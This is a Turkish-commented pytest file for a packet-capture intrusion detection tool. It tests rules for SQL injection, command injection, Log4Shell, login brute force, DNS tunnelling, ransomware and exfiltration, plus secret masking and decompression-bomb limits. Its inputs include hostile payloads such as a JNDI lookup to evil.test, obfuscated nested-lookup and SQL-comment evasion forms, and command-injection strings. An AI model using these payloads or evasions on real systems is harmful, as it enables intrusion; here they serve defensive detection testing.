# tests/test_audit4_rules.py
"""Üçüncü denetimin düzeltmelerini denetleyen turun bulguları: yanlış alarm, atlatma, sızıntı ve karesel süre."""
import gzip
import random
import struct
import time
from types import SimpleNamespace
from urllib.parse import quote

import pytest
from scapy.all import DNS, DNSQR, IP, UDP, Ether

from modules.app_layer.ber import read_element
from modules.app_layer.http import read_http
from modules.app_layer.ja4 import is_grease
from modules.app_layer.secret_masking import mask_secrets, strip_sql_comments
from modules.capture_stream import CaptureStream
from modules.fast_headers import HeaderReader
from modules.models import ThreatSeverity
from modules.parser import PCAPParser
from modules.rules.context import DetectionContext
from modules.rules.log4shell import detect_log4shell
from modules.threat_detector import ThreatDetector
from tests.test_audit3_rules import OUTSIDE, SERVER, _found, _get, _packet, _post, _queries, _rename, _stream, _web

RANDOM = random.Random(4)
LOW, MEDIUM, HIGH, CRITICAL = (
    ThreatSeverity.LOW, ThreatSeverity.MEDIUM, ThreatSeverity.HIGH, ThreatSeverity.CRITICAL)
JNDI = "${jndi:ldap://evil.test/a}"


def _search(text: str):
    return _get("/search?q=" + quote(text))


# --- web: sıradan metin suçlanmasın ---

@pytest.mark.parametrize("text", [
    "TV 40 or 43 in (109 cm)", "student's union table tennis", '10" or 12 # pizza', "size 8 or 9 like 10",
    "Pick 2 and (select size, color)", "F'#", "project = X and 'Epic Link' != ''", "a eq 'b' and 'x' <> ''",
    "rock'n'roll & dig vinyl.com", "garden&dig shovel.shop", "x;{head,body}", "a & {head,tail}",
])
def test_ordinary_searches_are_not_attacks(text):
    assert _found(_search(text), "SEC-SQLI-001") == []
    assert _found(_search(text), "SEC-CMDI-001") == []


@pytest.mark.parametrize("query", [
    "SELECT * FROM t WHERE a LIKE'%a%' AND b = _utf8mb4'app'", "SELECT a FROM t WHERE a='x'AND 1=1 -- don't",
    "# don't\nSELECT a FROM t WHERE b = 1 AND 1=1", "REPLACE INTO t VALUES ('1 union select 2')",
    "CREATE VIEW v AS SELECT 1 FROM t WHERE 1=1 AND EXISTS (SELECT 1 FROM b)",
])
def test_database_panels_run_whole_queries(query):
    assert _found(_post("sql=" + quote(query)), "SEC-SQLI-001") == []


def test_address_repeated_in_a_digest_header_is_not_an_attack():
    header = b"""Authorization: Digest username="a", uri="/x?f=Name eq 'A' and Price = 5", response="0a1b" """
    assert _found(_get("/x", header), "SEC-SQLI-001") == []
    assert _found(_get("/x", b"Authorization: Digest username=\"" + JNDI.encode() + b'"'), "SEC-LOG4SHELL-001")


# --- web: atlatma ---

@pytest.mark.parametrize("header", [b"X-A: ", b"Cookie: a=", b"User-Agent: Mozilla "])
def test_decoy_and_padding_do_not_hide_a_header_attack(header):
    assert _found(_get("/", header + b"${a}" + b"x" * 600 + JNDI.encode()), "SEC-LOG4SHELL-001") == [MEDIUM]


def test_second_user_agent_is_read():
    assert _found(_get("/", b"User-Agent: a", b"User-Agent: " + JNDI.encode()), "SEC-LOG4SHELL-001") == [MEDIUM]


@pytest.mark.parametrize("depth", [5, 63, 64, 66, 70, 73, 200])
@pytest.mark.parametrize("name", ["a", "a" * 17])
def test_nested_lookups_of_any_depth(depth, name):
    letter = "j"
    for _ in range(depth):
        letter = f"${{{name}:-{letter}}}"
    assert _found(_get("/?a=${" + letter + "ndi:ldap://evil.test/a}"), "SEC-LOG4SHELL-001") == [MEDIUM]


def test_long_comment_and_line_break_forms():
    assert _found(_search("1' union/*" + "a" * 90 + "*/select 1,2-- "), "SEC-SQLI-001") == [MEDIUM]
    assert _found(_search("1\r\nid"), "SEC-CMDI-001") == [MEDIUM]
    assert strip_sql_comments("a/*x*/b/*!50000c*/ /*d") == "a b c  /*d"


def test_form_type_with_a_misleading_parameter():
    body = "{=1&id=1' UNION SELECT 1,2-- "
    kind = "application/x-www-form-urlencoded; x=json"
    assert _found(_post(body, kind), "SEC-SQLI-001") == [MEDIUM]


# --- web: gizli değer ve süre ---

@pytest.mark.parametrize("pad", range(436, 452))
def test_secret_split_by_the_user_agent_limit(pad):
    agent = b"a" * pad + b" password: Gizl1Anahtar9 " + b"b" * 60 + JNDI.encode()
    assert "Gizl1" not in str(read_http(b"GET / HTTP/1.1\r\nUser-Agent: " + agent + b"\r\n\r\n"))


@pytest.mark.parametrize("body", [
    "{=1&%70assword=Gizl1Anahtar9' or 1=1 -- &id=1' UNION SELECT 1,2-- ", "x=1;cat+/etc/a;ss''hpass+-p+Gizl1Anahtar9",
])
def test_encoded_secret_does_not_reach_the_sample(body):
    findings = ThreatDetector().detect(_post(body, "text/plain"))
    assert findings
    assert "Gizl1" not in str(findings)


@pytest.mark.parametrize("text, expected", [
    ("http://ad:parola@a.test/x", "http://***@a.test/x"), ("http://a.test:8080", "http://a.test:8080"),
    ("http://a.test:80/x@y", "http://a.test:80/x@y"), ("http://ad:paro", "http://***"),
])
def test_password_inside_an_address(text, expected):
    assert mask_secrets(text) == expected


@pytest.mark.parametrize("unit, tail", [("://", ""), (":a", "/"), ("/*a", ""), ("${", ""), ("curl -u ", "")])
def test_long_header_is_read_quickly(unit, tail):
    header = b"X-A: ${://a" + (unit * (16000 // len(unit)) + tail).encode()
    started = time.perf_counter()
    for _ in range(5):
        DetectionContext(_web(b"GET / HTTP/1.1\r\n" + header + b"\r\n\r\n"))
    assert time.perf_counter() - started < 1.5


def test_many_names_and_flows_to_one_address():
    packets = _get("/?a=" + JNDI) + [
        _packet(1, "9.9.9.9", 53, SERVER, 5000, "UDP", application_protocol="DNS",
                dns_answers=tuple((OUTSIDE, f"n{part}x{i}.test") for i in range(30)))
        for part in range(100)
    ] + [_packet(2 + i / 100, SERVER, 1000 + i, OUTSIDE, 389, flags="S") for i in range(6000)]
    context = DetectionContext(packets)
    started = time.perf_counter()
    detect_log4shell(context)
    assert time.perf_counter() - started < 2


# --- giriş sayfaları ---

def _logins(path, body=b"user=a&password=b"):
    request = b"POST %s HTTP/1.1\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\n\r\n%s"
    return [
        _packet(i, OUTSIDE, 40000 + i, SERVER, 80, flags="PA", application_protocol="HTTP",
                app=read_http(request % (path(i).encode(), len(body), body)))
        for i in range(40)
    ]


@pytest.mark.parametrize("path", [
    lambda _i: "/login", lambda i: f"/login/x{i}", lambda i: f"/login/{i}/{i}", lambda i: "/" * (i + 1) + "login",
    lambda i: "/%6cogin" if i % 2 else "/login",
])
def test_changing_the_login_path_does_not_hide_the_attempts(path):
    assert _found(_logins(path), "SEC-WEB-LOGIN-001") == [MEDIUM]


def test_creating_numbered_users_is_not_a_login_attempt():
    assert _found(_logins(lambda i: f"/users/{i}"), "SEC-WEB-LOGIN-001") == []


@pytest.mark.parametrize("name", [b"wp.getUsersBlogs", b" wp.getUsersBlogs", b"wp.getProfile"])
def test_xmlrpc_login_calls(name):
    body = b"<methodCall><methodName>" + name + b"</methodName></methodCall>"
    assert _found(_logins(lambda _i: "/xmlrpc.php", body), "SEC-WEB-LOGIN-001") == [MEDIUM]


# --- DNS ---

def _letters(length):
    return "".join(RANDOM.choice("bcdfghjklmnpqrstvwxz") for _ in range(length))


@pytest.mark.parametrize("prefix", ["1.2.3.4", ".".join("0123456789abcdef" * 2)])
def test_address_in_front_does_not_hide_tunnel_data(prefix):
    names = [f"{prefix}.{_letters(50)}.{_letters(50)}.evil.com" for _ in range(80)]
    assert CRITICAL in _found(_queries(names, step=0.5), "SEC-DNS-TUNNEL-001")


def test_readable_queries_do_not_lower_a_command_channel():
    channel = _queries(["c2.evil.com"] * 60, "TXT", step=0.9)
    cover = _queries([f"{a}-{b}.evil.com" for a in ("green", "blue", "river", "stone", "happy", "maria", "daily")
                      for b in ("kitchen", "travel", "garden", "photo", "studio", "books", "music")], step=1)
    assert _found(channel, "SEC-DNS-TUNNEL-001") == [HIGH]
    assert HIGH in _found(channel + cover, "SEC-DNS-TUNNEL-001")


# --- fidye yazılımı, sızıntı, sıkıştırma ---

@pytest.mark.parametrize("name", [
    lambda i: f"d/rapor.docx.v{i}", lambda i: f"d/a.sql.2025-12-{i:02d}",
])
def test_versions_and_dates_are_not_ransomware(name):
    assert _found([_rename(i, name(i), i * 0.7) for i in range(60)], "SEC-RANSOMWARE-SMB-001") == []


def test_pool_of_extensions_is_still_ransomware():
    pool = [_letters(5) for _ in range(10)]
    renames = [_rename(i, f"d/belge{i}.docx.{pool[i % 10]}", i * 0.7) for i in range(60)]
    assert _found(renames, "SEC-RANSOMWARE-SMB-001") == [MEDIUM]


def test_a_few_tcp_packets_beside_a_call():
    call = _stream(70_000_000, 60_000_000, 200)
    side = [_packet(50 + i, call[0].src_ip, 50000, call[0].dst_ip, 443, flags="PA", length=300) for i in range(3)]
    assert _found(call, "SEC-EXFIL-001") == [LOW]
    assert _found(call + side, "SEC-EXFIL-001") == [LOW]


def test_one_huge_record_does_not_fill_the_memory(tmp_path, monkeypatch):
    monkeypatch.setattr("modules.capture_stream._FREELY_EXPANDED_BYTES", 1_000_000)
    path = tmp_path / "bomba.pcap"
    with gzip.open(path, "wb") as stream:
        stream.write(struct.pack("<IHHiIII", 0xA1B2C3D4, 2, 4, 0, 0, 65535, 1))
        stream.write(struct.pack("<IIII", 1, 0, 60_000_000, 60_000_000) + bytes(60_000_000))
    parser = PCAPParser(path)
    assert parser.parse() == []
    assert any("Sıkıştırılmış" in note for note in parser.capture_notes)



# --- bilerek konan hatalardan kaçanlar ---

def test_indefinite_ber_length_is_refused():
    assert read_element(b"\x30\x80\x02\x01\x05", 0, 5) is None
    assert read_element(b"\x30\x81\x02\x05\x00", 0, 5) == (0x30, 3, 5)


@pytest.mark.parametrize("code, expected", [(0x0A0A, True), (0xFAFA, True), (0x1A2A, False), (0x0A1A, False)])
def test_only_equal_bytes_are_grease(code, expected):
    assert is_grease(code) is expected


@pytest.mark.parametrize("resolution, expected", [(10**6, 5.0), (2**127, 0.0)])
def test_absurd_time_resolution(resolution, expected):
    metadata = SimpleNamespace(tshigh=0, tslow=5_000_000, tsresol=resolution)
    assert PCAPParser._epoch_time(metadata, False) == expected


@pytest.mark.parametrize("filler, expected", [(2000, []), (0, [MEDIUM])])
def test_open_quote_is_normal_only_in_a_cut_body(filler, expected):
    query = "SELECT a FROM t WHERE b = 1 AND 1=1 AND c = '" + "x" * filler
    assert _found(_post("sql=" + quote(query)), "SEC-SQLI-001") == expected


def test_compressed_stream_is_never_asked_for_more_than_the_limit(tmp_path, monkeypatch):
    monkeypatch.setattr("modules.capture_stream._FREELY_EXPANDED_BYTES", 1000)
    monkeypatch.setattr("modules.capture_stream._MAX_EXPANSION", 1)
    path = tmp_path / "a.gz"
    path.write_bytes(gzip.compress(bytes(100_000)))
    stream = CaptureStream(path)
    asked = []
    read = stream._stream.read
    monkeypatch.setattr(stream._stream, "read", lambda size: asked.append(size) or read(size))
    assert stream.read(3_000_000_000) == b""
    assert stream.expanded_too_much
    assert asked == [1001]
    stream.close()


@pytest.mark.parametrize("sport, dport", [(53, 4789), (4789, 53)])
def test_dns_port_beside_a_tunnel_port_is_left_to_scapy(sport, dport):
    query = DNS(qd=DNSQR(qname="a.b"))
    frame = bytes(Ether() / IP(src="1.1.1.1", dst="2.2.2.2") / UDP(sport=sport, dport=dport) / query)
    assert HeaderReader().read(frame) is None
